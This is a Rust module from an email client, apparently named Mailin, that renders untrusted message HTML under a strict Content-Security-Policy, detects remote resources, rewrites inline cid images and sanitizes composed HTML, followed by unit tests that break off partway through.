//! Safe HTML rendering for message bodies.
//!
//! This module is deliberately free of toolkit types: the GTK client hands the
//! document to WebKit and the Windows client hands it to WebView2, but both use
//! the same policy. Email HTML is untrusted input. Mailin never enables
//! JavaScript, plugins or file access, and it injects a Content-Security-Policy
//! that blocks every network request unless the user explicitly allows remote
//! content for the message. Inline `cid:` images are rewritten to `data:` URLs
//! so they work offline without touching the network.

use base64::Engine as _;
use base64::engine::general_purpose::STANDARD;

/// Build the document handed to the platform web view.
///
/// Colors follow the system `color-scheme` through `light-dark()`, so the
/// document always renders with the palette the reader is also themed with
/// and no palette values are duplicated in the core.
pub fn document(html: &str, allow_remote: bool, inline_images: &[(String, String)]) -> String {
    document_with_nonce(html, allow_remote, inline_images).0
}

/// The document and the nonce its scripts must carry.
///
/// The policy only allows scripts with that nonce, so a front-end that
/// needs a script of its own (the Windows reader adds a find-in-message
/// helper) can add one that the browser accepts.
pub fn document_with_nonce(
    html: &str,
    allow_remote: bool,
    inline_images: &[(String, String)],
) -> (String, String) {
    let html = rewrite_cid_images(html, inline_images);
    let image_sources = if allow_remote {
        "data: cid: http: https:"
    } else {
        "data: cid:"
    };
    let nonce = format!("mailin-{}", uuid::Uuid::new_v4().simple());
    let policy = format!(
        "default-src 'none'; img-src {image_sources}; style-src 'unsafe-inline'; \
         font-src data:; media-src 'none'; script-src 'nonce-{nonce}'; frame-src 'none'; \
         base-uri 'none'; form-action 'none';"
    );
    let head = format!(
        "<meta charset=\"utf-8\">\
         <meta http-equiv=\"Content-Security-Policy\" content=\"{policy}\">\
         <meta name=\"referrer\" content=\"no-referrer\">\
         <meta name=\"color-scheme\" content=\"light dark\">\
         <style>\
           html, body {{ background: light-dark(#ffffff, #1e1e1e); color: light-dark(#1c1c1c, #eeeeee); }}\
           body {{ margin: 0; padding: 0; font: 14px/1.5 system-ui, \"Segoe UI\", Cantarell, sans-serif;\
                   overflow-wrap: anywhere; }}\
           img, video {{ max-width: 100%; height: auto; }}\
           table {{ max-width: 100%; }}\
           pre {{ white-space: pre-wrap; }}\
           blockquote {{ margin-left: 1em; padding-left: 1em;\
                         border-left: 3px solid rgba(128, 128, 128, 0.4); }}\
           a {{ color: light-dark(#1c71d8, #78aeed); }}\
           @media (forced-colors: active) {{\
             html, body {{ background: Canvas; color: CanvasText; }}\
             a {{ color: LinkText; }}\
             blockquote {{ border-left-color: CanvasText; }}\
           }}\
         </style>"
    );
    // Lock down navigation and form submission even though the policy already
    // blocks scripts. The script carries a nonce so mail-authored scripts stay
    // blocked while our own interceptor runs.
    let navigation_guard = format!(
        "<script nonce=\"{nonce}\">\
           document.addEventListener('click', function (event) {{\
             var link = event.target && event.target.closest ? event.target.closest('a') : null;\
             if (link) {{ event.preventDefault(); }}\
           }}, true);\
           document.addEventListener('submit', function (event) {{ event.preventDefault(); }}, true);\
         </script>"
    );
    let head = format!("{head}{navigation_guard}");
    let html = ensure_document_lang(html.as_ref());
    (inject_head(&html, &head), nonce)
}

/// Whether the HTML refers to a network resource that the policy would block.
pub fn has_remote_content(html: &str) -> bool {
    let lower = html.to_ascii_lowercase();
    let bytes = lower.as_bytes();

    // CSS `url(...)` (with optional whitespace and quotes) and `@import` may
    // appear inside a <style> block or an inline style attribute.
    if lower.contains("@import") || has_remote_css_url(&lower) {
        return true;
    }

    // Tag-level attributes: `attr = "value"` with arbitrary whitespace and an
    // optional quote, and absolute http(s) or protocol-relative values.
    let mut i = 0;
    while let Some(open) = find_bytes(bytes, i, b"<") {
        let end = scan_tag_end(bytes, open);
        if end == bytes.len() {
            break;
        }
        let tag = &lower[open..end];
        if is_remote_tag(tag) {
            return true;
        }
        i = end + 1;
    }
    false
}

pub(crate) fn find_bytes(haystack: &[u8], from: usize, needle: &[u8]) -> Option<usize> {
    let mut i = from;
    while i + needle.len() <= haystack.len() {
        if &haystack[i..i + needle.len()] == needle {
            return Some(i);
        }
        i += 1;
    }
    None
}

/// Index of the `>` closing the tag starting at `open`, aware of quoted
/// attribute values. Returns `bytes.len()` when the tag is unterminated.
pub(crate) fn scan_tag_end(bytes: &[u8], open: usize) -> usize {
    let mut i = open + 1;
    let mut quote = 0u8;
    while i < bytes.len() {
        let c = bytes[i];
        if quote != 0 {
            if c == quote {
                quote = 0;
            }
            i += 1;
            continue;
        }
        match c {
            b'"' | b'\'' => {
                quote = c;
                i += 1;
            }
            b'>' => return i,
            _ => i += 1,
        }
    }
    i
}

/// Detect `url( ... )` with an absolute http(s) or protocol-relative target,
/// allowing whitespace and optional quotes around the URL.
fn has_remote_css_url(lower: &str) -> bool {
    let bytes = lower.as_bytes();
    let mut i = 0;
    while let Some(start) = find_bytes(bytes, i, b"url(") {
        let mut j = start + 4;
        while j < bytes.len() && bytes[j].is_ascii_whitespace() {
            j += 1;
        }
        if j < bytes.len() && (bytes[j] == b'"' || bytes[j] == b'\'') {
            j += 1;
        }
        while j < bytes.len() && bytes[j].is_ascii_whitespace() {
            j += 1;
        }
        if lower[j..].starts_with("http://")
            || lower[j..].starts_with("https://")
            || lower[j..].starts_with("//")
        {
            return true;
        }
        i = start + 4;
    }
    false
}

/// Check whether one of the given attribute names on this tag holds an
/// absolute http(s) or protocol-relative URL.
fn attr_holds_remote_url(tag: &str, attr: &str) -> bool {
    let bytes = tag.as_bytes();
    let attr_bytes = attr.as_bytes();
    let mut i = 0;
    while let Some(rel) = find_bytes(bytes, i, attr_bytes) {
        // Left boundary: must not be part of a longer attribute name, e.g.
        // "data-x" must not match "data", or "srcset" match "src".
        let left_ok = rel == 0
            || !(bytes[rel - 1].is_ascii_alphanumeric()
                || bytes[rel - 1] == b'-'
                || bytes[rel - 1] == b'_');
        let after = rel + attr_bytes.len();
        if left_ok {
            let remote = if attr == "srcset" {
                attr_srcset_is_remote(bytes, after)
            } else {
                attr_tail_is_remote(bytes, after)
            };
            if remote {
                return true;
            }
        }
        i = rel + attr_bytes.len();
    }
    false
}

/// After the attribute name, expect optional whitespace, `=`, optional
/// whitespace, then the attribute value (quoted or unquoted).
pub(crate) fn attr_value_span(bytes: &[u8], mut i: usize) -> Option<(usize, usize)> {
    while i < bytes.len() && bytes[i].is_ascii_whitespace() {
        i += 1;
    }
    if bytes.get(i) != Some(&b'=') {
        return None;
    }
    i += 1;
    while i < bytes.len() && bytes[i].is_ascii_whitespace() {
        i += 1;
    }
    match bytes.get(i) {
        Some(quote @ (b'"' | b'\'')) => {
            let start = i + 1;
            let mut end = start;
            while end < bytes.len() && bytes[end] != *quote {
                end += 1;
            }
            Some((start, end))
        }
        _ => {
            let start = i;
            let mut end = i;
            while end < bytes.len() && !bytes[end].is_ascii_whitespace() && bytes[end] != b'>' {
                end += 1;
            }
            Some((start, end))
        }
    }
}

fn is_remote_url(value: &[u8]) -> bool {
    value.starts_with(b"http://") || value.starts_with(b"https://") || value.starts_with(b"//")
}

/// After the attribute name, expect the value to consist of a single
/// http(s)/protocol-relative URL.
fn attr_tail_is_remote(bytes: &[u8], after: usize) -> bool {
    let Some((start, end)) = attr_value_span(bytes, after) else {
        return false;
    };
    is_remote_url(&bytes[start..end])
}

/// `srcset` values are comma-separated `<url> <descriptor>` candidates; a
/// remote candidate anywhere in the list will be fetched by the browser.
fn attr_srcset_is_remote(bytes: &[u8], after: usize) -> bool {
    let Some((start, end)) = attr_value_span(bytes, after) else {
        return false;
    };
    bytes[start..end].split(|b| *b == b',').any(|part| {
        let trimmed = trim_ascii(part);
        let token_end = trimmed
            .iter()
            .position(|b| b.is_ascii_whitespace())
            .unwrap_or(trimmed.len());
        is_remote_url(&trimmed[..token_end])
    })
}

fn trim_ascii(value: &[u8]) -> &[u8] {
    let start = value
        .iter()
        .position(|b| !b.is_ascii_whitespace())
        .unwrap_or(value.len());
    let end = value
        .iter()
        .rposition(|b| !b.is_ascii_whitespace())
        .map_or(start, |end| end + 1);
    &value[start..end]
}

/// A tag that will fetch a remote resource when rendered. `<a>`/`<area>` hrefs
/// are user-navigable links, not auto-loaded resources, so `href` on those
/// tags does not count.
fn is_remote_tag(tag: &str) -> bool {
    let navigable = tag.starts_with("<a") || tag.starts_with("<a>") || tag.starts_with("<area");

    for attr in [
        "src",
        "srcset",
        "action",
        "formaction",
        "background",
        "poster",
        "data",
    ] {
        if attr_holds_remote_url(tag, attr) {
            return true;
        }
    }
    if !navigable && attr_holds_remote_url(tag, "href") {
        return true;
    }
    has_remote_css_url(tag)
}

/// Assemble the final document with the policy head **before any mail
/// content**.
///
/// A `<meta http-equiv="Content-Security-Policy">` only governs content the
/// parser sees *after* it. Inserting the policy at the mail's own `<head>`
/// tag let a `<script>` or tracking `<img>` placed before that tag run
/// first — fatal on the Windows reader, where scripts are enabled for the
/// nonce'd find helper and the CSP is the only script boundary. The policy
/// is therefore always prepended, ahead of every byte of mail HTML.
///
/// The mail keeps its place inside a real document: an existing `<html>`
/// tag is reused (so its `lang` survives), otherwise a wrapper is created.
/// A mail-authored `<head>` is renamed to `<div data-mailin-head>` — its
/// metadata (title, meta, link, base) must not compete with the policy, and
/// browsers would relocate such content out of the body anyway.
fn inject_head(html: &str, head: &str) -> String {
    // `to_ascii_lowercase` only changes ASCII bytes, so the lowercased
    // string has the same length and byte offsets as the original.
    let lower = html.to_ascii_lowercase();
    debug_assert_eq!(lower.len(), html.len());
    let mask = structural_mask(lower.as_bytes());

    let mut output = String::with_capacity(html.len() + head.len() + 64);
    output.push_str("<!DOCTYPE html>");

    // Content before the mail's `<html>` tag (a stray script or tracker)
    // must not stay ahead of the policy: it is moved into the body below.
    let (prelude, tail_start, wrap_body) = if let Some(start) = find_tag(&mask, b"<html")
        && let Some(end) = find_byte_from(&mask, start, b'>')
    {
        // Reuse the mail's `<html …>` tag (it carries the lang attribute
        // added by `ensure_document_lang`), then open our own head.
        output.push_str(&html[start..=end]);
        output.push_str("<head>");
        output.push_str(head);
        output.push_str("</head>");
        (&html[..start], end + 1, false)
    } else {
        output.push_str("<html lang=\"en\"><head>");
        output.push_str(head);
        output.push_str("</head><body>");
        ("", 0, true)
    };

    // Neutralize mail-authored head tags so they cannot introduce a second
    // head or re-declare policy-relevant metadata after ours.
    if !prelude.is_empty() {
        output.push_str(&neutralize_head_tags(prelude));
    }
    output.push_str(&neutralize_head_tags(&html[tail_start..]));
    if wrap_body {
        output.push_str("</body>");
    }
    output.push_str("</html>");
    output
}

/// Rename real `<head …>` / `</head>` tags in mail content to a `div`, and
/// strip policy-relevant metadata (`<meta http-equiv=…>`, `<base>`) so mail
/// cannot re-declare the Content-Security-Policy or a base URL after ours.
/// Comment, raw-text and quoted-attribute regions are masked so literals
/// inside them are left untouched.
fn neutralize_head_tags(html: &str) -> String {
    let lower = html.to_ascii_lowercase();
    debug_assert_eq!(lower.len(), html.len());
    let mask = structural_mask(lower.as_bytes());
    let mut output = String::with_capacity(html.len());
    let mut cursor = 0usize;
    let mut search = 0usize;
    while search < mask.len() {
        // Find the next real opening or closing head tag.
        let open = find_tag(&mask[search..], b"<head").map(|offset| search + offset);
        let close = find_bytes(&mask[search..], 0, b"</head")
            .map(|offset| search + offset)
            .filter(|start| {
                mask.get(start + "</head".len())
                    .is_none_or(|b| b.is_ascii_whitespace() || *b == b'>')
            });
        let meta = find_tag(&mask[search..], b"<meta").map(|offset| search + offset);
        let base = find_tag(&mask[search..], b"<base").map(|offset| search + offset);
        let candidates = [
            open.map(|start| (start, TagKind::HeadOpen)),
            close.map(|start| (start, TagKind::HeadClose)),
            meta.map(|start| (start, TagKind::Meta)),
            base.map(|start| (start, TagKind::Base)),
        ];
        let Some((start, kind)) = candidates
            .into_iter()
            .flatten()
            .min_by_key(|(start, _)| *start)
        else {
            break;
        };
        let end = match find_byte_from(&mask, start, b'>') {
            Some(end) => end,
            // Unterminated tag (e.g. raw text masked to EOF): keep the rest
            // of the document verbatim instead of dropping it.
            None => {
                output.push_str(&html[cursor..]);
                return output;
            }
        };
        output.push_str(&html[cursor..start]);
        match kind {
            TagKind::HeadOpen => {
                // Keep any attributes (they are inert on a div) but not the tag.
                let attrs = &html[start + "<head".len()..end];
                output.push_str("<div data-mailin-head");
                output.push_str(attrs);
                output.push('>');
            }
            TagKind::HeadClose => output.push_str("</div>"),
            TagKind::Meta => {
                // Only http-equiv metas are policy-relevant; charset and
                // name metas (referrer, color-scheme, viewport) are inert
                // duplicates and may stay.
                let tag_lower = &lower[start..=end];
                if tag_lower.contains("http-equiv") {
                    output.push_str("<!-- mailin: removed http-equiv meta -->");
                } else {
                    output.push_str(&html[start..=end]);
                }
            }
            TagKind::Base => {
                output.push_str("<!-- mailin: removed base tag -->");
            }
        }
        cursor = end + 1;
        search = cursor;
    }
    output.push_str(&html[cursor..]);
    output
}

#[derive(Clone, Copy)]
enum TagKind {
    HeadOpen,
    HeadClose,
    Meta,
    Base,
}

/// Ensure the document has an `<html lang="…">` attribute so screen readers
/// and spellcheckers use a sensible language (M4-E). Documents that already
/// declare a language are left untouched.
fn ensure_document_lang(html: &str) -> String {
    let lower = html.to_ascii_lowercase();
    debug_assert_eq!(lower.len(), html.len());
    let mask = structural_mask(lower.as_bytes());

    let Some(start) = find_tag(&mask, b"<html") else {
        return html.to_owned();
    };
    let Some(end) = find_byte_from(&mask, start, b'>') else {
        return html.to_owned();
    };
    // The attribute may sit on the `<html …>` tag itself.
    if html[start..end].to_ascii_lowercase().contains("lang=") {
        return html.to_owned();
    }
    let insert = start + "<html".len();
    let mut output = String::with_capacity(html.len() + 10);
    output.push_str(&html[..insert]);
    output.push_str(" lang=\"en\"");
    output.push_str(&html[insert..]);
    output
}

/// Mask out the parts of the document where `<head` / `<html` matches would
/// be meaningless: HTML comments, raw-text elements (`<script>`, `<style>`,
/// `<textarea>`, `<title>`) and quoted attribute values. The returned vector
/// has the same length as `bytes`; masked bytes become ASCII spaces so byte
/// offsets line up with the original string.
pub(crate) fn structural_mask(bytes: &[u8]) -> Vec<u8> {
    let mut mask = bytes.to_vec();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] != b'<' {
            i += 1;
            continue;
        }
        // Comment: <!-- ... --> (an unterminated comment masks to EOF).
        if bytes[i..].starts_with(b"<!--") {
            let end = find_bytes(bytes, i + 4, b"-->")
                .map(|end| end + 3)
                .unwrap_or(bytes.len());
            for b in &mut mask[i..end] {
                *b = b' ';
            }
            i = end;
            continue;
        }
        // Raw-text element: <script>...</script>, <style>...</style>,
        // <textarea>...</textarea>, <title>...</title>.
        if let Some(raw) = raw_text_open(bytes, i) {
            let tag_end = scan_tag_end(bytes, i);
            // A self-closing raw-text element has no content to mask.
            let end = if tag_end < bytes.len() && tag_end > i && bytes[tag_end - 1] == b'/' {
                tag_end + 1
            } else {
                find_raw_text_close(bytes, tag_end, raw)
                    .map_or(bytes.len(), |close| scan_tag_end(bytes, close) + 1)
            };
            for b in &mut mask[i..end] {
                *b = b' ';
            }
            i = end;
            continue;
        }
        // Ordinary tag: blank quoted attribute values so e.g.
        // <div data-x="<head>"> cannot be mistaken for an element.
        if i + 1 < bytes.len() && bytes[i + 1].is_ascii_alphabetic() {
            let end = scan_tag_end(bytes, i);
            mask_quoted_values(bytes, &mut mask, i, end);
            i = end + 1;
            continue;
        }
        i += 1;
    }
    mask
}

/// If `bytes[i..]` opens a raw-text element, return the lowercased tag name
/// (without the leading `<`).
fn raw_text_open(bytes: &[u8], i: usize) -> Option<&'static [u8]> {
    for name in [b"script".as_slice(), b"style", b"textarea", b"title"] {
        let rest = &bytes[i + 1..];
        if rest.len() >= name.len()
            && rest[..name.len()].eq_ignore_ascii_case(name)
            && rest
                .get(name.len())
                .is_none_or(|b| b.is_ascii_whitespace() || *b == b'>' || *b == b'/')
        {
            return Some(name);
        }
    }
    None
}

/// Index of `</name` (case-insensitive) starting the raw-text close tag.
fn find_raw_text_close(bytes: &[u8], from: usize, name: &[u8]) -> Option<usize> {
    let mut i = from;
    while i < bytes.len() {
        if bytes[i] == b'<'
            && bytes.get(i + 1) == Some(&b'/')
            && bytes.len() >= i + 2 + name.len()
            && bytes[i + 2..i + 2 + name.len()].eq_ignore_ascii_case(name)
            && bytes
                .get(i + 2 + name.len())
                .is_none_or(|b| b.is_ascii_whitespace() || *b == b'>' || *b == b'/')
        {
            return Some(i);
        }
        i += 1;
    }
    None
}

/// Blank the quoted attribute values inside the tag starting at `open`
/// (indices up to `end`, i.e. the position of `>`).
fn mask_quoted_values(bytes: &[u8], mask: &mut [u8], open: usize, end: usize) {
    let mut i = open + 1;
    while i < end {
        let quote = bytes[i];
        if quote == b'"' || quote == b'\'' {
            let start = i;
            i += 1;
            while i < end && bytes[i] != quote {
                i += 1;
            }
            let stop = i.min(end);
            for b in &mut mask[start..stop] {
                *b = b' ';
            }
            if i < end {
                i += 1; // Skip the closing quote.
            }
        } else {
            i += 1;
        }
    }
}

/// Find a real tag `<name` in the mask: the match must end on a tag boundary
/// (whitespace, `/`, `>` or end of input) so `<head` does not match `<header>`.
fn find_tag(mask: &[u8], needle: &[u8]) -> Option<usize> {
    let mut i = 0;
    while let Some(start) = find_bytes(mask, i, needle) {
        let after = start + needle.len();
        let boundary = mask
            .get(after)
            .is_none_or(|b| b.is_ascii_whitespace() || *b == b'>' || *b == b'/');
        if boundary {
            return Some(start);
        }
        i = after;
    }
    None
}

fn find_byte_from(bytes: &[u8], from: usize, needle: u8) -> Option<usize> {
    let mut i = from;
    while i < bytes.len() {
        if bytes[i] == needle {
            return Some(i);
        }
        i += 1;
    }
    None
}

/// Replace `cid:` image references with the matching `data:` URLs.
///
/// Structural, not textual: only `src`/`srcset` attribute values of real
/// `<img>` elements are rewritten (comments, script text and other
/// attributes are masked out), and a reference matches only when the whole
/// content id is equal — `cid:logo` never corrupts `cid:logo2@x`. The old
/// global string replace did both, and could substitute into places a
/// browser would never read as an image URL.
pub fn rewrite_cid_images(html: &str, images: &[(String, String)]) -> String {
    if images.is_empty() {
        return html.to_owned();
    }
    // Normalize the lookup keys the same way `cid:` references are parsed.
    let lookup: Vec<(String, &str)> = images
        .iter()
        .filter_map(|(content_id, data_url)| {
            let id = content_id
                .trim()
                .trim_start_matches('<')
                .trim_end_matches('>')
                .trim();
            (!id.is_empty()).then(|| (id.to_owned(), data_url.as_str()))
        })
        .collect();
    if lookup.is_empty() {
        return html.to_owned();
    }

    let elements = crate::cid::img_elements(html);
    if elements.is_empty() {
        return html.to_owned();
    }

    let mut output = String::with_capacity(html.len());
    let mut cursor = 0usize;
    for (start, end) in elements {
        output.push_str(&html[cursor..start]);
        output.push_str(&rewrite_img_tag(&html[start..end], &lookup));
        cursor = end;
    }
    output.push_str(&html[cursor..]);
    output
}

/// Rewrite the `src`/`srcset` attribute values of one `<img>` tag.
fn rewrite_img_tag(tag: &str, lookup: &[(String, &str)]) -> String {
    let bytes = tag.as_bytes();
    let lower = tag.to_ascii_lowercase();
    // Collect the value spans of src/srcset, then rebuild the tag with the
    // substituted values. Spans are absolute within `tag`.
    let mut replacements: Vec<(usize, usize, String)> = Vec::new();
    for attr in ["src", "srcset"] {
        let mut i = 0;
        while let Some(rel) = find_bytes(lower.as_bytes(), i, attr.as_bytes()) {
            let left_ok = rel == 0
                || !(bytes[rel - 1].is_ascii_alphanumeric()
                    || bytes[rel - 1] == b'-'
                    || bytes[rel - 1] == b'_');
            let after = rel + attr.len();
            let right_ok = !bytes
                .get(after)
                .is_some_and(|byte| byte.is_ascii_alphanumeric() || *byte == b'-' || *byte == b'_');
            if left_ok
                && right_ok
                && let Some((start, end)) = attr_value_span(bytes, after)
            {
                let value = &tag[start..end];
                let rewritten = if attr == "src" {
                    rewrite_cid_value(value, lookup)
                } else {
                    rewrite_srcset(value, lookup)
                };
                if let Some(rewritten) = rewritten {
                    replacements.push((start, end, rewritten));
                }
            }
            i = rel + attr.len();
        }
    }
    if replacements.is_empty() {
        return tag.to_owned();
    }
    replacements.sort_by_key(|(start, _, _)| *start);
    let mut out = String::with_capacity(tag.len());
    let mut cursor = 0;
    for (start, end, value) in replacements {
        out.push_str(&tag[cursor..start]);
        // Preserve the attribute's quoting style. A data URL is base64 plus
        // a MIME type; escape whichever quote character delimits the value
        // so a hostile MIME type can never break out of the attribute.
        let quote = bytes.get(start.wrapping_sub(1)).copied();
        match quote {
            Some(q @ (b'"' | b'\'')) => {
                let q = q as char;
                out.push_str(&value.replace(q, &escape(&q.to_string())));
            }
            _ => {
                // Unquoted value: it must not contain whitespace, quotes or
                // `>`; a data URL that does cannot be written safely, so the
                // original reference is kept (the reader blocks it anyway).
                if value
                    .chars()
                    .any(|c| c.is_whitespace() || matches!(c, '"' | '\'' | '>' | '<' | '`'))
                {
                    out.push_str(&tag[start..end]);
                } else {
                    out.push_str(&value);
                }
            }
        }
        cursor = end;
    }
    out.push_str(&tag[cursor..]);
    out
}

/// The data URL for a whole `cid:` attribute value, if it matches a known id.
fn rewrite_cid_value(value: &str, lookup: &[(String, &str)]) -> Option<String> {
    let id = crate::cid::cid_content_id(value)?;
    lookup
        .iter()
        .find(|(known, _)| *known == id)
        .map(|(_, data_url)| (*data_url).to_owned())
}

/// Rewrite each candidate URL of a `srcset` value, keeping the descriptors.
fn rewrite_srcset(value: &str, lookup: &[(String, &str)]) -> Option<String> {
    let mut changed = false;
    let mut candidates = Vec::new();
    for candidate in value.split(',') {
        let trimmed = candidate.trim();
        if trimmed.is_empty() {
            continue;
        }
        let mut parts = trimmed.splitn(2, char::is_whitespace);
        let url = parts.next().unwrap_or_default();
        let descriptor = parts.next().unwrap_or("").trim();
        let rewritten = rewrite_cid_value(url, lookup);
        if let Some(data_url) = rewritten {
            changed = true;
            // data: URLs contain no whitespace, so the descriptor stays
            // separable.
            candidates.push(if descriptor.is_empty() {
                data_url
            } else {
                format!("{data_url} {descriptor}")
            });
        } else {
            candidates.push(trimmed.to_owned());
        }
    }
    changed.then(|| candidates.join(", "))
}

/// `data:` URL for an inline image.
pub fn data_url(mime_type: &str, bytes: &[u8]) -> String {
    let mime = if mime_type.trim().is_empty() {
        "application/octet-stream"
    } else {
        mime_type
    };
    format!("data:{mime};base64,{}", STANDARD.encode(bytes))
}

/// Escape text for HTML element content and quoted attributes.
pub fn escape(text: &str) -> String {
    let mut escaped = String::with_capacity(text.len());
    for character in text.chars() {
        match character {
            '&' => escaped.push_str("&amp;"),
            '<' => escaped.push_str("&lt;"),
            '>' => escaped.push_str("&gt;"),
            '"' => escaped.push_str("&quot;"),
            '\'' => escaped.push_str("&#39;"),
            other => escaped.push(other),
        }
    }
    escaped
}

/// Sanitize HTML for safe composition.
///
/// Backed by ammonia (html5ever): the input is parsed with the same tree
/// construction rules a browser uses, then rebuilt from an allowlist of
/// elements and attributes. A string scanner cannot model that tree and is
/// vulnerable to mutation-XSS (the output re-parsed by a browser differs
/// from what the scanner assumed); a real parser is immune by construction.
///
/// Policy: the formatting subset the composer offers, safe URL schemes for
/// links, `cid:`/`data:` images for inline attachments, and a CSS property
/// allowlist that excludes positioning (no full-viewport overlay redressing).
pub fn sanitize_html(input: &str) -> String {
    use std::collections::{HashMap, HashSet};
    use std::sync::OnceLock;

    static CLEANER: OnceLock<ammonia::Builder<'static>> = OnceLock::new();
    let cleaner = CLEANER.get_or_init(|| {
        let mut builder = ammonia::Builder::default();
        builder
            .tags(HashSet::from([
                "a",
                "b",
                "i",
                "u",
                "em",
                "strong",
                "p",
                "br",
                "div",
                "span",
                "ul",
                "ol",
                "li",
                "blockquote",
                "pre",
                "code",
                "h1",
                "h2",
                "h3",
                "h4",
                "h5",
                "h6",
                "img",
                "table",
                "thead",
                "tbody",
                "tr",
                "td",
                "th",
                "hr",
                "small",
                "sub",
                "sup",
                "del",
                "ins",
                "mark",
                "cite",
                "q",
            ]))
            // Script and style content is dropped entirely, not unwrapped.
            .clean_content_tags(HashSet::from(["script", "style"]))
            .generic_attributes(HashSet::from(["title", "lang", "dir", "style"]))
            .tag_attributes(HashMap::from([
                ("a", HashSet::from(["href", "hreflang"])),
                ("img", HashSet::from(["src", "alt", "width", "height"])),
                ("blockquote", HashSet::from(["cite"])),
                ("q", HashSet::from(["cite"])),
                ("ol", HashSet::from(["start"])),
                ("td", HashSet::from(["colspan", "rowspan", "align"])),
                ("th", HashSet::from(["colspan", "rowspan", "align"])),
                ("table", HashSet::from(["align", "summary"])),
            ]))
            // Links: http(s)/mailto only. Images: inline cid: attachments and
            // data: URLs the composer itself created from pasted images.
            .url_schemes(HashSet::from(["http", "https", "mailto", "cid", "data"]))
            .url_relative(ammonia::UrlRelative::PassThrough)
            .link_rel(Some("noopener noreferrer"))
            .strip_comments(true)
            // `data:` is only legitimate on images (pasted inline pictures).
            // A data: URL on a link navigates to attacker-controlled HTML
            // (data:text/html), so drop it there.
            .attribute_filter(|element, attribute, value| {
                if attribute == "href"
                    && value.trim_start().to_ascii_lowercase().starts_with("data:")
                {
                    return None;
                }
                if attribute == "src" && element != "img" {
                    return None;
                }
                Some(std::borrow::Cow::Borrowed(value))
            })
            // CSS allowlist: formatting only. position/display/float are out,
            // so a style attribute cannot build a click-jacking overlay.
            .filter_style_properties(HashSet::from([
                "color",
                "background-color",
                "font-family",
                "font-size",
                "font-weight",
                "font-style",
                "text-align",
                "text-decoration",
                "margin",
                "margin-left",
                "margin-right",
                "margin-top",
                "margin-bottom",
                "padding",
                "padding-left",
                "padding-right",
                "padding-top",
                "padding-bottom",
                "border",
                "border-left",
                "border-collapse",
                "width",
                "max-width",
                "height",
                "vertical-align",
                "white-space",
                "list-style-type",
            ]));
        builder
    });
    cleaner.clean(input).to_string()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn head_gets_the_policy_and_default_styles() {
        let document = document(
            "<html><head><title>x</title></head><body>hi</body></html>",
            false,
            &[],
        );
        assert!(document.contains("Content-Security-Policy"));
        assert!(document.contains("img-src data: cid:;"));
        assert!(document.contains("<title>x</title>"));
        assert!(
            document.find("Content-Security-Policy").unwrap() < document.find("<title>").unwrap()
        );
        assert!(document.contains("script-src 'nonce-"));
    }

    #[test]
    fn document_follows_forced_colors_in_high_contrast() {
        let document = document("<p>Hello</p>", false, &[]);
        assert!(document.contains("@media (forced-colors: active)"));
        assert!(document.contains("background: Canvas; color: CanvasText;"));
        assert!(document.contains("a { color: LinkText; }"));
        assert!(
            document.find("@media (forced-colors: active)").unwrap()
                < document.find("</style>").unwrap()
        );
    }

    #[test]
    fn remote_content_is_allowed_only_on_request() {
        let blocked = document("<p>x</p>", false, &[]);
        assert!(blocked.contains("img-src data: cid:;"));
        let allowed = document("<p>x</p>", true, &[]);
        assert!(allowed.contains("img-src data: cid: http: https:;"));
        assert!(allowed.contains("#1e1e1e"));
    }

    #[test]
    fn fragments_are_wrapped_in_a_complete_document() {
        let document = document("<p>Hello</p>", false, &[]);
        assert!(document.starts_with("<!DOCTYPE html><html lang=\"en\"><head>"));
        assert!(document.contains("<body><p>Hello</p></body>"));
    }

    #[test]
    fn cid_images_become_data_urls() {
        let document = document(
            "<img src=\"cid:logo@example.com\"><img src=\"cid:other\">",
            false,
            &[(
                "logo@example.com".into(),
                "data:image/png;base64,AAAA".into(),
            )],
        );
        assert!(document.contains("src=\"data:image/png;base64,AAAA\""));
        assert!(document.contains("src=\"cid:other\""));
    }

    #[test]
    fn cid_rewrite_does_not_corrupt_prefix_ids() {
        // Regression: the global string replace matched `cid:logo` inside
        // `cid:logo2@x`, corrupting the longer reference.
        let out = rewrite_cid_images(
            "<img src=\"cid:logo\"><img src=\"cid:logo2@x\">",
            &[("logo".into(), "data:image/png;base64,AAAA".into())],
        );
        assert!(out.contains("src=\"data:image/png;base64,AAAA\""));
        assert!(
            out.contains("src=\"cid:logo2@x\""),
            "the longer cid must survive untouched: {out}"
        );
    }

    #[test]
    fn cid_rewrite_ignores_comments_scripts_and_other_attributes() {
        // Regression: the string replace substituted into script text,
        // comments and non-src attributes — places a browser never reads as
        // an image URL.
        let html = concat!(
            "<script>var s = 'cid:logo';</script>",
            "<!-- cid:logo -->",
            "<img data-src=\"cid:logo\" src=\"cid:logo\">",
            "<a href=\"cid:logo\">link</a>",
        );
        let out = rewrite_cid_images(
            html,
            &[("logo".into(), "data:image/png;base64,AAAA".into())],
        );
        assert!(out.contains("var s = 'cid:logo';"), "script text: {out}");
        assert!(out.contains("<!-- cid:logo -->"), "comment: {out}");
        assert!(out.contains("data-src=\"cid:logo\""), "data-src: {out}");
        assert!(out.contains("href=\"cid:logo\""), "anchor href: {out}");
        assert!(
            out.contains("src=\"data:image/png;base64,AAAA\""),
            "the real img src must be rewritten: {out}"
        );
    }

    #[test]
    fn cid_rewrite_handles_srcset_and_quoting_styles() {
        let images = [("logo".to_string(), "data:image/png;base64,AAAA".to_string())];
        let out = rewrite_cid_images("<img srcset='cid:logo 1x, cid:missing 2x'>", &images);
        assert!(
            out.contains("data:image/png;base64,AAAA 1x"),
            "srcset candidate must be rewritten with its descriptor: {out}"
        );
        assert!(out.contains("cid:missing 2x"));
        // Single-quoted and unquoted values keep their style.
        let out = rewrite_cid_images("<img src='cid:logo'>", &images);
        assert!(out.contains("src='data:image/png;base64,AAAA'"), "{out}");
        let out = rewrite_cid_images("<img src=cid:logo>", &images);
        assert!(out.contains("src=data:image/png;base64,AAAA"), "{out}");
    }

    #[test]
    fn remote_resources_are_detected() {
        assert!(has_remote_content(
            "<p><img src=\"https://tracker.example/pixel.png\"></p>"
        ));
        assert!(has_remote_content(
            "<style>body { background: url(http://example.com/x) }</style>"
        ));
        assert!(has_remote_content(
            "<img src=\"//tracker.example/pixel.png\">"
        ));
        assert!(has_remote_content(
            "<style>body { background: url(//example.com/x) }</style>"
        ));
        assert!(!has_remote_content("<p>See https://example.com</p>"));
        assert!(!has_remote_content("<img src=\"cid:logo\">"));
        assert!(!has_remote_content(
            "<a href=\"https://example.com\">link</a>"
        ));
